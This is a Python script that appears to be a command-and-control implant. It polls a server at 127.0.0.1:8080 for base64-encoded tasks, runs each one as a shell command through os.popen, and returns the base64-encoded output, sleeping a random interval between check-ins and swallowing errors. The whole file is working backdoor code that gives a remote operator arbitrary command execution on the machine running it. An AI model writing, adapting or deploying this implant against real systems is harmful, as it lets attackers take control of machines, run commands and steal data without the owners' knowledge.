import base64
import os , socket , random , time
while True:
        client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
                client.connect(('127.0.0.1', 8080))
                client.send(b"L2dldF90YXNr")
                client.settimeout(10)
                command=client.recv(4096)
                command = base64.b64decode(command)
                print(command)
                result=os.popen(command.decode()).read()
                result = base64.b64encode(result.encode('utf-8'))
                resp=b"L3NlbmRfcmVzdWx0\n"
                print(resp+result)
                client.sendall(resp+result)
                client.close()
                time.sleep(random.randint(5,10))
        except Exception as e:
                 print(e)
                 time.sleep(10)
                 continue
